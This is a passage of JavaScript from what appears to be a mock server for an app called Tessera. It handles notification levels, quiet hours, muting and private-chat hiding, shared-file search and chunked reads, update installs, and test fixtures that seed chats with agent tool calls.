  const data = Buffer.from(JSON.stringify({ event: { type: 'notification', notification: notificationPayload(n) } }));
  for (const c of clients) if ((!n.kind || c.automaticNotifications) && (!ns.off.has(c.deviceId) || n.kind === 'test') && notificationDelivery(n, c)) c.sendRaw(data);
}
// The notification center (store/notify.rs): `kind` says what it's about, a `quiet` one is never a
// system notification, `replace` keeps one per chat ("unread": until read; "same": one per run).
// An empty `notifications_seen` tells devices their notification center changed.
const inboxChanged = () => broadcast({ type: 'notifications_seen', ids: [] });
function notificationDelivery(n, conn) {
  if (!notificationVisible(n, conn) || n.quiet || n.seen) return false;
  if (n.kind === 'test') return !n.device || n.device === conn?.deviceId;
  if (n.urgent) return true;
  const view = notifyState().presence.get(conn?.deviceId);
  return !(view && now() - view.at < 45000 && view.chats.includes(n.session_id));
}
function addNotification({ title, body = '', says = '', session_id = null, from = 'Tessera', urgent = false, delay = 0, kind = '', quiet = false, replace = null, source_key = '', source = '', reason = '', alert_reason = '', level = '', device = null, read = false, private: privateHint = false }) {
  const ns = notifyState();
  const t = now();
  const bot = state.sessions.get(session_id)?.info.bot_id;
  source ||= kind === 'helper' ? 'helper' : source_key.startsWith('job_') ? 'job' : bot ? 'bot' : session_id ? 'chat' : 'system';
  source_key ||= bot ? `bot_${bot}` : session_id ? (source === 'chat' ? session_id : `${source}_${session_id}`) : 'system';
  level ||= ['approval', 'secret', 'question', 'sign_in', 'reminder', 'test'].includes(kind) || ['requested', 'security', 'owner_failure'].includes(alert_reason) || (kind === 'error' && source === 'chat') ? 'page' : kind === 'helper' || (quiet && kind !== 'job') ? 'silent' : 'digest';
  urgent = alert_reason === 'security' || (urgent && (alert_reason === 'requested' || kind === 'test'));
  reason ||= kind === 'test' ? 'you asked for a test alert' : kind === 'reminder' ? 'a reminder you asked for' : alert_reason === 'owner_failure' ? 'work you started stopped and needs you' : alert_reason === 'security' ? 'the sender reported a security incident' : alert_reason === 'requested' ? 'the sender says you asked to be alerted for this result' : ['approval', 'secret', 'question', 'sign_in'].includes(kind) ? 'your answer or approval is needed' : level === 'digest' ? `${kind === 'job' ? 'scheduled work waits' : 'updates and finished replies wait'} for the summary unless you asked for an alert` : 'routine activity, kept without an alert';
  // A muted chat is quiet whoever speaks in it, its bot as well.
  const rules = ns.policy.sources.filter((s) => (s.key === source_key || s.key === session_id) && (s.kind == null || s.kind === kind));
  const rank = { page: 0, digest: 1, silent: 2 };
  for (const rule of rules) if (kind !== 'test' && rank[rule.level] > rank[level]) { level = rule.level; reason = LESS[level]; }
  if (kind !== 'test' && ns.policy.preset === 'inbox') { level = 'silent'; reason = 'you chose that nothing alerts you'; }
  if (kind === 'finished' && !urgent && [...ns.presence.values()].some(v => t - v.at < 45000 && v.chats.includes(session_id))) { level = 'silent'; reason = 'you were watching this chat'; }
  ns.securityPages ??= new Map();
  if (level === 'page' && alert_reason === 'security' && ['bot','job'].includes(source)) {
    if (t - (ns.securityPages.get(source_key) || 0) < 4 * 3600000) { level = 'digest'; reason = 'this source already alerted you to security news in the last four hours'; }
    else ns.securityPages.set(source_key,t);
  }
  const minute = new Date(t).getHours() * 60 + new Date(t).getMinutes();
  const p = ns.policy;
  const inQuiet = p.quiet && (p.quiet_from < p.quiet_to ? minute >= p.quiet_from && minute < p.quiet_to : p.quiet_from > p.quiet_to && (minute >= p.quiet_from || minute < p.quiet_to));
  // What the person set for a time comes then: a reminder, and what a schedule at hours they named was asked to tell.
  const run = alert_reason === 'requested' && (state.jobRuns ?? []).find((r) => r.session_id === session_id && t - r.started_at < 3600000);
  const hours = run && state.jobs.find((j) => j.id === run.job_id)?.schedule.split(' ').at(-4);
  const onTime = kind === 'reminder' || /^\d+(,\d+)*$/.test(hours || '');
  if (level === 'page' && !urgent && !onTime && inQuiet) { level = 'digest'; reason = 'it is quiet at night: this waited for the morning'; }
  quiet = kind === 'digest' ? false : level !== 'page';
  if (read) {
    level = 'silent';
    reason = 'routine activity, kept without an alert';
    ns.list = ns.list.filter((n) => n.source_key !== source_key || !/^Scheduled task (finished|recovered)$/.test(n.title));
  }
  if (!delay && !read && !['finished', 'test', 'digest', 'reminder'].includes(kind)) {
    const duplicate = [...ns.list].reverse().find((n) => n.sent && n.source_key === source_key && n.title === title && n.body === body && (n.kind || '') === kind && n.urgent === urgent);
    if (duplicate && !urgent) { duplicate.repeat_count = (duplicate.repeat_count || 1) + 1; duplicate.due_at = t; duplicate.reason = 'it says the same as an earlier one'; inboxChanged(); return { ...notificationPayload(duplicate), grouped_into: duplicate.id }; }
  }
  const fields = { level, source, reason, alert_reason, repeat_count: 1, title: String(title || from).slice(0, 80), body: String(body).slice(0, 600), from, ...(says ? { says } : {}), ...(device ? { device } : {}), urgent: !!urgent, ...(kind ? { kind } : {}), ...(source_key ? { source_key } : {}), ...(quiet ? { quiet: true } : {}), ...((privateHint || state.sessions.get(session_id)?.info.private) ? { private: true } : {}) };
  const earlier = replace === 'unread' && session_id
    ? [...ns.list].reverse().find((x) => x.sent && !x.seen && x.session_id === session_id && (x.kind ?? '') === kind)
    : null;
  if (earlier) {
    const same = ['title', 'body', 'from', 'urgent'].every((k) => earlier[k] === fields[k]) && !!earlier.quiet === quiet && !!earlier.private === !!fields.private;
    if (same) return notificationPayload(earlier);
    const previous = earlier.id;
    ns.list = ns.list.filter((n) => n.id !== previous);
    for (const shown of ns.shown.values()) shown.delete(previous);
    broadcast({ type: 'notifications_seen', ids: [previous] });
  }
  const n = { id: ns.nextId++, ...fields, session_id, created_at: t, due_at: t + delay * 1000, sent: delay <= 0, seen: read };
  ns.list.push(n);
  pruneNotifications();
  if (n.sent && !n.urgent && !n.quiet) for (const [device, view] of ns.presence) {
    if (t - view.at < 45000 && view.chats.includes(n.session_id)) { const shown = ns.shown.get(device) ?? new Set(); shown.add(n.id); ns.shown.set(device, shown); }
  }
  if (!quiet) broadcastNotification(n);
  inboxChanged();
  if (!n.sent)
    later(delay * 1000, () => {
      if (!ns.list.includes(n)) return;
      n.sent = true;
      broadcastNotification(n);
      inboxChanged();
    });
  return notificationPayload(n);
}
const LESS = { silent: 'you muted it', digest: 'you chose to hear less from it' };
/** The kind a chat's need (`now.needs`) has as an entry. */
const newsKind = (need) => (need.kind === 'login' ? 'secret' : 'approval');
const plainWords = (md) => String(md ?? '').replace(/^\s*(?:[-*+>]|#+)\s+|[*_`]/gm, '').replace(/\s+/g, ' ').trim();
// An entry's two lines (engine/notify/lines.rs): whose news, by the name that has now, and what it wants or says.
function newsWho(n) {
  if (n.kind === 'digest') return notifyState().policy.hourly ? 'Hourly summary' : 'Daily summary';
  const key = n.source_key ?? '';
  if (key.startsWith('bot_')) return botById(key.slice(4))?.name ?? n.from;
  if (key.startsWith('job_')) return state.jobs.find((j) => j.id === key || `job_${j.id}` === key)?.name ?? n.from;
  const chat = state.sessions.get(n.session_id), bot = chat && botById(chat.info.bot_id);
  return chat ? `${bot ? `${bot.name} · ` : ''}${chat.info.title || 'Untitled chat'}` : n.from || 'Tessera';
}
function newsSays({ kind = '', title, body }, who) {
  const said = plainWords(body);
  const told = (verb, what) => (what ? `${verb}: ${what}` : verb);
  const both = !said || said === title ? title : `${title}${/[.!?:…]$/.test(title) ? '' : '.'} ${said}`;
  const failed = (why) => { const [stopped] = whyStopped(why); return stopped.startsWith('Stopped') ? stopped : `Failed: ${stopped}`; };
  const of = kind === 'job' && /^Scheduled task (\w+)$/.exec(title)?.[1];
  const rest = said.replace(who, '').replace(/^: /, '');
  if (of) return of === 'failed' && rest ? failed(rest) : { paused: 'Paused: Reply to go on', recovered: 'Works again' }[of] ?? told(of[0].toUpperCase() + of.slice(1), rest.replace(/\.$/, ''));
  if (kind === 'finished' && title === 'Finished') return told('Finished', said.replace(/^Worked [^.]*\.\s*/, ''));
  if (kind === 'error' && title === 'Stopped by an error') return failed(body.replace(/^After [^:]*: /, ''));
  if (kind === 'error' && title === 'Paused') return 'Paused: Reply to go on';
  if (!kind && said && ["Waiting for the model", "Waiting for your Claude plan's limit"].includes(title)) return said;
  if (kind === 'secret') return 'Needs a password or sign-in';
  if (kind === 'test') return 'This is a test';
  return kind === 'reminder' ? `Reminder: ${both}` : kind === 'helper' ? told(title, said) : both;
}
const IN_PRIVATE = { approval: 'Needs you', secret: 'Needs you', question: 'Needs you', sign_in: 'Needs you', finished: 'Finished', error: 'Stopped' };
function notificationPayload({ device: _, ...n }) {
  const hidden = n.private || state.sessions.get(n.session_id)?.info.private;
  if (hidden) n = { ...n, private: true, title: 'Tessera', body: '', from: '', reason: 'private chat activity', source_key: '' };
  // (`mock_inbox { no_lines: true }`: a server from before the two lines sends neither.)
  if (notifyState().noLines) return { ...n, says: undefined };
  const who = hidden ? 'Private chat' : newsWho(n);
  return { ...n, who, says: hidden ? IN_PRIVATE[n.kind] ?? 'New activity' : n.says || newsSays(n, who) };
}
function pruneNotifications() {
  const ns = notifyState();
  const keep = new Set(ns.list.filter((n) => n.sent && n.due_at >= now() - 30 * DAY).sort((a, b) => b.due_at - a.due_at || b.id - a.id).slice(0, 500));
  ns.list = ns.list.filter((n) => !n.sent || keep.has(n));
}
/** A chat's: all of them, or those of one kind. */
function forgetNotifications(sid, kind) {
  if (!state.notify) return;
  const gone = state.notify.list.filter((n) => n.session_id === sid && (!kind || n.kind === kind)).map((n) => n.id);
  state.notify.list = state.notify.list.filter((n) => !gone.includes(n.id));
  if (gone.length) broadcast({ type: 'notifications_seen', ids: gone });
}
/** A device may see it: about no chat, or a chat that is there and not another device's private one. */
function notificationVisible(n, conn) {
  return !n.session_id || (state.sessions.has(n.session_id) && seesSession(n.session_id, conn?.deviceId));
}
function checkNotificationIds(ids, conn) {
  if (ids.length > 600) throw badRequest('too many notifications at once');
  for (const id of ids) {
    const n = notifyState().list.find((x) => x.id === id);
    if (n && !notificationVisible(n, conn)) throw notFound('no such notification');
  }
}
// Who a notification is from, like the server: the bot, else the chat (a private chat's title never).
function senderOf(rec) {
  if (rec?.info.private) return 'Private chat';
  const bot = rec?.info.bot_id ? botById(rec.info.bot_id) : null;
  if (bot) return bot.name;
  return rec?.info.title || 'Tessera';
}
// `text` (tests): the file's contents, typed like the server types a text file.
const TEXT_MIME = [[/\.(txt|log)$/i, 'text/plain'], [/\.(md|markdown)$/i, 'text/markdown'], [/\.json$/i, 'application/json'], [/\.csv$/i, 'text/csv'], [/\.(py|rs|ts|js|sh)$/i, 'text/plain']];
/** The kinds of files a word stands for, as their types begin (store/search.rs `kind_of`). */
const FILE_KINDS = [[['photos', 'pictures', 'images', 'screenshots'], ['image/']], [['videos', 'movies', 'clips'], ['video/']], [['recordings', 'audio'], ['audio/']], [['files', 'documents', 'attachments'], ['']]];
const fileKind = (word) => FILE_KINDS.find(([names]) => word.length > 3 && names.some((n) => n.startsWith(word)))?.[1];
/** What somebody typed in a message, without the notes about its files. */
const typedText = (e) => e.content.filter((c) => c.type === 'text' && !/^\[Attached (image|file): /.test(c.text)).map((c) => c.text).join('\n');
function shareFile({ session_id = null, board_id = null, name, size = 2048, source = 'agent', mime, text, data, width, height, duration_ms, sound, deep_color, path }) {
  notifyState();
  let bytes;
  if (typeof text === 'string') {
    bytes = Buffer.from(text, 'utf8');
    size = bytes.length;
  } else if (typeof data === 'string') { // base64: a real picture or recording
    bytes = Buffer.from(data, 'base64');
    if (size > bytes.length) bytes = Buffer.concat([bytes, Buffer.alloc(size - bytes.length)]); // a big file, padded
    size = bytes.length;
  } else {
    bytes = Buffer.alloc(size, 0);
    for (let i = 0; i < size; i++) bytes[i] = 32 + ((i * 7) % 90);
  }
  const textMime = typeof text === 'string' ? TEXT_MIME.find(([re]) => re.test(name))?.[1] : undefined;
  const file = { id: `f${hex(8)}`, name, mime: mime ?? textMime ?? (/\.pdf$/i.test(name) ? 'application/pdf' : /\.csv$/i.test(name) ? 'text/csv' : 'application/octet-stream'), size, created_at: now(), session_id, board_id, source, path: path ?? `/home/demo/.local/share/tessera/shared/${name}`, ...(width && height ? { width, height } : {}), ...(duration_ms ? { duration_ms } : {}), ...(deep_color ? { deep_color } : {}), ...(sound ? { sound } : {}) };
  state.sharedFiles.set(file.id, { file, bytes });
  broadcast({ type: 'file_shared', file });
  return file;
}
Object.assign(handlers, {
  get_notification_policy() {
    const ns = notifyState();
    if (ns.noPolicy) throw badRequest('Unknown request: get_notification_policy');
    return ns.policy;
  },
  set_notification_policy({ policy }) {
    if (policy.daily_at.length > 4 || policy.daily_at.some((m) => m < 0 || m >= 1440) || policy.quiet_from < 0 || policy.quiet_from >= 1440 || policy.quiet_to < 0 || policy.quiet_to >= 1440) throw badRequest('choose valid times');
    const { sources, time_zone } = notifyState().policy;
    notifyState().policy = { ...policy, ...(policy.time_zone || time_zone ? { time_zone: policy.time_zone || time_zone } : {}), sources };
    inboxChanged();
    return notifyState().policy;
  },
  set_notification_source({ key, level, kind = null }, conn) {
    const ns = notifyState();
    const n = ns.list.find((n) => n.source_key === key && !n.private && notificationVisible(n, conn));
    const old = ns.policy.sources.find((s) => s.key === key);
    // A chat can be muted before it ever sent anything.
    const chat = seesSession(key, conn?.deviceId) && state.sessions.get(key)?.info;
    if (!n && !old && (!chat || chat.private)) throw badRequest('no such notification source');
    ns.policy.sources = ns.policy.sources.filter((s) => s.key !== key || (kind !== null && (s.kind ?? null) !== kind));
    if (level) {
      ns.policy.sources.push({ key, name: n || chat ? newsWho(n ?? { session_id: key }) : old.name, level, ...(kind === null ? {} : { kind }) });
      for (const n of ns.list.filter((n) => (n.source_key === key || n.session_id === key) && (kind === null || (n.kind || '') === kind))) {
        if (level === 'silent' || (level === 'digest' && n.level === 'page')) { n.level = level; n.quiet = true; n.reason = LESS[level]; }
      }
    }
    inboxChanged();
    return ns.policy;
  },
  test_notification(p, conn) {
    if (notifyState().list.some((n) => n.kind === 'test' && !n.sent)) throw badRequest('a test alert is already on its way');
    return addNotification({ title: 'Test alert', body: 'This is how Tessera lets you know when it needs you.', kind: 'test', source: 'system', source_key: 'system_test', urgent: true, delay: p.delay_secs || 0, device: p.here ? conn.deviceId : null });
  },
  report_notification_delivery(p, conn) { checkNotificationIds(p.ids || [], conn); for (const id of p.ids || []) { const ids = notifyState().delivered.get(id) || new Set(); ids.add(conn.deviceId); notifyState().delivered.set(id, ids); } return null; },
  notification_deliveries(p, conn) { checkNotificationIds([p.id], conn); return deviceList(conn).filter((d) => d.client !== 'machine').map((d) => ({ device_id: d.id, name: d.name, delivered: notifyState().delivered.get(p.id)?.has(d.id) || false })); },
  mock_digest() {
    const ns = notifyState();
    const rows = ns.list.filter((n) => n.sent && !n.seen && !n.private && n.level === 'digest' && n.kind !== 'digest' && !n.digest_done);
    if (!rows.length) return null;
    rows.forEach((n) => { n.digest_done = true; });
    const groups = new Map();
    for (const n of rows.reverse()) {
      const { who, says } = notificationPayload(n);
      const source = groups.get(n.source_key) || { who, count: 0, said: [] };
      source.count += n.repeat_count;
      if (source.said.length < 3) source.said.push(says);
      groups.set(n.source_key, source);
    }
    const all = [...groups.values()], updates = all.reduce((n, { count }) => n + count, 0);
    return addNotification({ title: 'Daily summary', body: all.map(({ who, count, said }) => `${who}${count > 1 ? ` (${count})` : ''}: ${said.join(', ')}`).join('\n'),
      says: `${updates} ${updates === 1 ? 'update' : 'updates'}: ${all.slice(0, 3).map((x) => x.who).join(', ')}${all.length > 3 ? ` and ${all.length - 3} more` : ''}`,
      kind: 'digest', source_key: 'system_digest', source: 'system', level: 'digest', reason: 'the summary of what could wait, without sound' });
  },
  negotiate_notifications(_p, conn) {
    if (notifyState().legacy) throw badRequest('invalid request: unknown variant `negotiate_notifications`');
    conn.automaticNotifications = true;
    return true;
  },
  notification_presence(p, conn) {
    if (notifyState().legacy) throw badRequest('invalid request: unknown variant `notification_presence`');
    if (p.active) {
      notifyState().presence.set(conn.deviceId, { at: now(), chats: p.session_ids ?? [] });
      const shown = notifyState().shown.get(conn.deviceId) ?? new Set();
      for (const n of notifyState().list) if (!n.urgent && n.sent && !n.quiet && (p.session_ids || []).includes(n.session_id)) shown.add(n.id);
      notifyState().shown.set(conn.deviceId, shown);
    }
    else notifyState().presence.delete(conn.deviceId);
    return null;
  },
  pending_notifications_v2(p, conn) {
    if (notifyState().legacy) throw badRequest('invalid request: unknown variant `pending_notifications_v2`');
    return handlers.pending_notifications(p, conn, true);
  },
  list_devices(_p, conn) {
    const ns = notifyState();
    machinesState(); // machines are paired devices too
    return state.devices.map((d) => ({ ...d, current: d.id === conn.deviceId, notify: !ns.off.has(d.id), online: deviceOnline(d.id) }));
  },
  set_device_notify(p, conn) {
    const id = need(p, 'id');
    if (!state.devices.some((d) => d.id === id)) throw notFound('no such device');
    const ns = notifyState();
    if (p.notify) ns.off.delete(id);
    else ns.off.add(id);
    return handlers.list_devices({}, conn);
  },
  list_notifications(_p, conn) {
    pruneNotifications();
    const ns = notifyState();
    const visible = ns.list.filter((n) => notificationVisible(n, conn));
    const sched = visible.filter((n) => !n.sent).sort((a, b) => a.due_at - b.due_at);
    return [...sched, ...visible.filter((n) => n.sent).sort((a, b) => b.due_at - a.due_at || b.id - a.id).slice(0, 50)].map(notificationPayload);
  },
  list_notification_inbox(_p, conn) {
    if (notifyState().legacy) throw badRequest('invalid request: unknown variant `list_notification_inbox`');
    pruneNotifications();
    const visible = notifyState().list.filter((n) => notificationVisible(n, conn));
    return [...visible.filter((n) => !n.sent).sort((a, b) => a.due_at - b.due_at), ...visible.filter((n) => n.sent).sort((a, b) => b.due_at - a.due_at || b.id - a.id).slice(0, 500)].map(notificationPayload);
  },
  clear_notifications(p, conn) {
    if (notifyState().legacy) throw badRequest('invalid request: unknown variant `clear_notifications`');
    const ids = p.ids ?? [];
    checkNotificationIds(ids, conn);
    const ns = notifyState();
    // What a chat still waits for only its answer takes away (inbox.rs `still_asks`).
    const asks = (n) => ['approval', 'secret'].includes(n.kind) && state.sessions.get(n.session_id)?.info.now?.needs?.length;
    const gone = ns.list.filter((n) => n.sent && ids.includes(n.id) && !asks(n)).map((n) => n.id);
    ns.list = ns.list.filter((n) => !gone.includes(n.id));
    if (gone.length) broadcast({ type: 'notifications_seen', ids: gone });
    return null;
  },
  // Notification fixtures: an older server, a missing chat, what a chat waits for (listed after two seconds,
  // engine/inbox.rs `wait_for_user`), or a server-made item.
  mock_inbox(p) {
    if (p.legacy !== undefined) notifyState().legacy = !!p.legacy;
    if (p.no_lines !== undefined) notifyState().noLines = !!p.no_lines;
    if (p.missing) state.sessions.delete(p.missing);
    if (p.waits) {
      const need = state.sessions.get(p.waits)?.info.now?.needs?.[0];
      if (!need) throw badRequest('that chat waits for nothing');
      return addNotification({ kind: newsKind(need), session_id: p.waits, from: senderOf(state.sessions.get(p.waits)), replace: 'unread',
        ...(need.kind === 'login' ? { title: 'Password or sign-in needed', body: 'Open the chat to enter it securely.' }
          : { title: need.kind === 'question' ? 'Needs your input' : 'Needs your approval', body: need.what, says: need.what }) });
    }
    if (p.add) return addNotification({ from: 'Tessera', ...p.add });
    return null;
  },
  send_notification(p) {
    const rec = p.session_id ? getRec(p) : null;
    return addNotification({ title: p.title, body: p.body, session_id: p.session_id ?? null, from: senderOf(rec), alert_reason: 'requested', delay: p.delay_secs ?? 0 });
  },
  pending_notifications(_p, conn, automatic = false) {
    const ns = notifyState();
    const shown = ns.shown.get(conn.deviceId) ?? new Set();
    const on = !ns.off.has(conn.deviceId);
    const due = ns.list.filter((n) => !n.sent && notificationVisible(n, conn)).map((n) => n.due_at);
    return {
      new: ns.list.filter((n) => (on || n.kind === 'test') && (!n.kind || automatic) && n.sent && !n.quiet && !n.seen && !shown.has(n.id) && notificationDelivery(n, conn)).map(notificationPayload),
      seen: ns.list.filter((n) => n.seen && shown.has(n.id)).map((n) => n.id),
      next_due: on && due.length ? Math.min(...due) : undefined,
      waiting: [],
    };
  },
  ack_notifications(p, conn) {
    checkNotificationIds(p.ids ?? [], conn);
    const ns = notifyState();
    const shown = ns.shown.get(conn.deviceId) ?? new Set();
    for (const id of p.ids ?? []) shown.add(id);
    ns.shown.set(conn.deviceId, shown);
    return null;
  },
  seen_notifications(p, conn) {
    checkNotificationIds(p.ids ?? [], conn);
    const ns = notifyState();
    const ids = ns.list.filter((n) => n.sent && !n.seen && ((p.ids ?? []).includes(n.id) || (p.session_id && n.session_id === p.session_id)));
    // A quiet item about a chat's activity read within a minute was never news: it goes.
    const notNews = (n) => n.quiet && ['approval', 'helper', 'finished', 'error'].includes(n.kind) && now() < n.due_at + 60_000;
    for (const n of ids) n.seen = true;
    ns.list = ns.list.filter((n) => !ids.includes(n) || !notNews(n));
    if (ids.length) broadcast({ type: 'notifications_seen', ids: ids.map((n) => n.id) });
    // Somebody was in the chat: how it ended is no news any more (`looked_at`).
    const rec = state.sessions.get(p.session_id);
    if (rec?.info.now?.done) {
      delete rec.done, delete rec.says?.done;
      emitSession(rec);
    }
    return null;
  },
  cancel_notification(p, conn) {
    checkNotificationIds([p.id], conn);
    const ns = notifyState();
    const i = ns.list.findIndex((n) => n.id === p.id);
    if (i < 0) throw notFound('no such notification');
    ns.list.splice(i, 1);
    broadcast({ type: 'notifications_seen', ids: [p.id] });
    return null;
  },
  list_shared_files(p) {
    notifyState();
    const all = [...state.sharedFiles.values()].map((x) => x.file);
    if (!p.session_id && !p.board_id) throw badRequest('give a session_id or a board_id');
    const found = all.filter((f) => p.session_id ? f.session_id === p.session_id : f.board_id === p.board_id).reverse();
    const ms = state.filePace?.list; // slow (tests)
    return ms ? new Promise((done) => setTimeout(() => done(found), ms)) : found;
  },
  // The pictures and files of all chats, the newest first: by their names, by what was written with them, or by a word for a
  // kind of them ("photos", "files"). A picture that stands in its message has no place of its own (store/search.rs `find_shared`).
  search_files(p) {
    notifyState();
    const asked = String(need(p, 'query')).toLowerCase().split(/\s+/).filter(Boolean), kind = asked.map(fileKind).find(Boolean), words = asked.filter((w) => !fileKind(w));
    if (!kind && words.every((w) => [...w].length < 2)) return [];
    const has = (text) => words.every((w) => hasWord(text, w)), hits = [];
    const add = (file, said, seq) => {
      if ((!kind || kind.some((k) => file.mime.startsWith(k))) && has(`${file.name}\n${said}`)) hits.push({ file, said: truncate(plainWords(said), 140), session_title: state.sessions.get(file.session_id)?.info.title ?? '', ...(seq ? { seq } : {}) });
    };
    for (const { file } of state.sharedFiles.values()) {
      if (!file.session_id || state.sessions.get(file.session_id)?.info.private) continue;
      const with_ = state.sessions.get(file.session_id)?.entries.find((e) => e.kind === 'user' && textOf(e.content).includes(` · saved at ${file.path}]`));
      add(file, with_ ? typedText(with_) : '', with_?.seq);
    }
    for (const { info, entries } of state.sessions.values()) for (const e of info.private ? [] : entries) if (e.kind === 'user' && !e.author) e.content.forEach((part, i) => {
      const note = /^\[Attached image: (.+?) · /.exec(e.content[i + 1]?.text ?? '');
      if (part.type === 'image' && !/ · saved at /.test(e.content[i + 1]?.text ?? '')) add({ id: `sent:${info.id}:${e.seq}:${i}`, name: note?.[1] ?? 'Photo', mime: part.mime, size: Buffer.byteLength(part.data, 'base64'), created_at: e.ts, session_id: info.id, source: 'upload', path: '' }, typedText(e), e.seq);
    });
    return hits.sort((a, b) => b.file.created_at - a.file.created_at).slice(0, p.limit ?? 12);
  },
  read_shared_file(p) {
    notifyState();
    const sent = /^sent:([^:]+):(\d+)(?:\.(\d+))?:(\d+)$/.exec(need(p, 'id')), kept = sent && state.sessions.get(sent[1])?.entries.find((e) => e.seq === Number(sent[2]) && (!sent[3] || e.ts === Number(sent[3])))?.content?.[sent[4]];
    const x = sent ? kept?.type === 'image' && { bytes: Buffer.from(kept.data, 'base64') } : state.sharedFiles.get(p.id);
    if (!x) throw notFound('this file is no longer on the server');
    x.reads = (x.reads ?? 0) + 1;
    const off = Math.max(0, p.offset ?? 0);
    const pace = (state.filePace ??= {});
    (x.asked ??= []).push(off);
    pace.flying = (pace.flying ?? 0) + 1;
    x.most = Math.max(x.most ?? 0, pace.flying);
    if (pace.fail > 0) { pace.fail--; pace.flying--; throw new RpcError(pace.code ?? 'internal', pace.message ?? 'the disk was busy'); }
    const len = Math.min(1 << 20, Math.max(1, p.len ?? 1 << 20));
    const part = x.bytes.subarray(off, off + len);
    const piece = { data: part.toString('base64'), offset: off, size: x.bytes.length, eof: off + part.length >= x.bytes.length };
    // Slow (tests): one piece after the other at `ms` each would hide that several are asked for, so each takes its own
    // time. `line`: that is what a slow line does, one behind the other.
    if (!pace.ms) { pace.flying--; return piece; }
    const at = Date.now(), due = (pace.free = Math.max(at, (pace.line && pace.free) || 0) + pace.ms);
    return new Promise((done) => setTimeout(() => { pace.flying--; done(piece); }, due - at));
  },
  // ── UPDATES (engine/updates.rs) ──
  get_updates: () => updateStatus(),
  async check_updates() {
    const u = updatesHere();
    await sleep(u.story.look ?? 300);
    if (u.finds) { applyUpdates(u.finds); u.finds = null; }
    else if (!u.status.problem) u.status.checked_at = now();
    return updatesChanged();
  },
  set_updates(p, conn) {
    updatesFromBrowser(conn);
    const { status: s } = updatesHere();
    if (typeof p.check === 'boolean') s.check = p.check;
    if (typeof p.auto === 'boolean') s.auto = p.auto;
    return updatesChanged();
  },
  install_update(p, conn) {
    updatesFromBrowser(conn);
    const u = updatesHere(), s = u.status;
    if (u.refuse) throw badRequest(u.refuse);
    if (!s.latest || p.version !== s.latest.version) throw badRequest(`Tessera ${p.version} isn't the newest version any more. Look again.`);
    if (p.version === state.serverInfo.version) { // This server is there already: the others may follow.
      (u.presses ??= []).push({ ...p });
      if (p.computers) void (async () => { for (const c of s.computers.filter((c) => c.state === 'ready')) await updateComputerStory(c); })();
      return updateStatus();
    }
    if (s.way.type !== 'itself') throw badRequest(s.way.why);
    (u.presses ??= []).push({ ...p });
    if (!s.step) void updateStory(p.computers === true);
    return updateStatus();
  },
  update_computer(p, conn) {
    updatesFromBrowser(conn);
    const u = updatesHere(), c = u.status.computers.find((x) => x.id === need(p, 'id'));
    if (!c) throw notFound('no such computer');
    (u.presses ??= []).push({ ...p });
    void updateComputerStory(c);
    return updateStatus();
  },
  // `mock_notify` (tests): an explicitly requested message/reminder, like send_notification.
  mock_notify(p) {
    const rec = p.session_id ? getRec(p) : null;
    return addNotification({ title: p.title, body: p.body, kind: p.kind, session_id: rec?.info.id ?? null, from: senderOf(rec), alert_reason: p.alert_reason ?? 'requested', urgent: p.urgent, delay: p.delay ?? 0 });
  },
  // `mock_share { session_id?, board_id?, name, size?, source?, text? }` (tests): an agent shares a file in a
  // chat (a `share_file` call and its result), or a web view downloads one (`source: "web_view"`).
  mock_share(p) {
    const name = String(need(p, 'name'));
    if (p.source === 'web_view') return shareFile({ ...p, name });
    const rec = getRec(p);
    const file = shareFile({ session_id: rec.info.id, name, size: p.size ?? 2048, source: p.source ?? 'agent', text: p.text });
    if (file.source === 'upload') {
      // A text file's text goes in the message (as the server's attach() does), else a note on it.
      const body = typeof p.text === 'string' ? `\`\`\`\n${p.text}\n\`\`\`` : '(Binary file: use tools that understand it, e.g. `pdftotext` for PDFs.)';
      addEntry(rec, { kind: 'user', content: [{ type: 'text', text: 'Here is the file' }, { type: 'text', text: `[Attached file: ${name} · ${Math.ceil(file.size / 1024)} KB · saved at ${file.path}]\n${body}` }] });
    }
    if (file.source === 'agent') {
      const call = { type: 'tool_call', id: `call_s${hex(4)}`, name: 'share_file', arguments: { path: `out/${name}` } };
      addEntry(rec, { kind: 'assistant', content: [{ type: 'text', text: `Here is ${name}.` }, call], model: rec.info.model, usage: zeroUsage(), stop: 'tool_use' });
      addEntry(rec, { kind: 'tool_result', call_id: call.id, tool: 'share_file', content: [{ type: 'text', text: `Shared ${name} in the chat; the user can download it from there.` }], is_error: false, details: { file } });
    }
    return file;
  },
});

// ─── what an agent shows is seen in the chat ─────────────────────────────────
// `board_drawn { id, version, drawing }` → null: a device tells how it drew a visual (listed by GET /__mock/drawn).
// POST /__mock/draw-chat { title?, model?, running?, private?, turns: [{ q, steps?: [step], answer? }] }: a finished chat, as stored.
// A step: { say?, show: 'name', title?, html? | markdown? | image?: base64 png, mime?, legacy?, inline? } (the same
// name again updates that board), { fail: 'why' } (a `whiteboard show` that failed), { share: { name, mime?, data?,
// size?, width?, height? }, by?: 'whiteboard' }, { bash: 'command' }, or any other call { tool, args?, text?, details?, picture?: { mime, data } }.
// `{name}` in `say` and `answer` becomes the board's id. `sent: [{ name, mime?, text? | data?, size? }]`: files that went
// with the question (`picture: true`: as a picture). → { session, boards: { name: id }, calls: { 'name:1': call id }, files: { name: id } }.
function seedDrawChat({ title = 'Shown in the chat', turns = [], model, private: priv = false } = {}) {
  const id = `ses_${hex(6)}`, t0 = now() - 60 * MIN, items = [], boards = new Map(), calls = {}, files = {};
  const fill = (text) => String(text).replace(/\{([a-z][a-z0-9_-]*)\}/gi, (all, name) => boards.get(name)?.id ?? all);
  let n = 0;
  for (const [i, turn] of turns.entries()) {
    const asked = U(String(turn.q ?? `Question ${i + 1}`));
    for (const { picture, ...x } of turn.sent ?? []) {
      // (`picture: true`: one that models take goes as it is, its name after it.)
      if (picture) { asked.content.push({ type: 'image', mime: x.mime, data: x.data }, { type: 'text', text: `[Attached image: ${x.name} · ${humanBytes(x.data.length * .75)} · saved at /srv/uploads/${x.name}]` }); continue; }
      const file = shareFile({ session_id: id, source: 'upload', ...x });
      files[file.name] = file.id;
      asked.content.push({ type: 'text', text: `[Attached file: ${file.name} · ${humanBytes(file.size)} · saved at ${file.path}]\n${x.text !== undefined ? `\`\`\`\n${x.text}\n\`\`\`` : '(Binary file: use tools that understand it.)'}` });
    }
    items.push(asked);
    for (const s of turn.steps ?? []) {
      const call = `call_d${hex(3)}${++n}`;
      const say = s.say ? [fill(s.say)] : [];
      if (s.bash) { items.push(A(...say, CALL(call, 'bash', { command: s.bash })), R(call, 'bash', 'ok', { details: { exit_code: 0 } })); continue; }
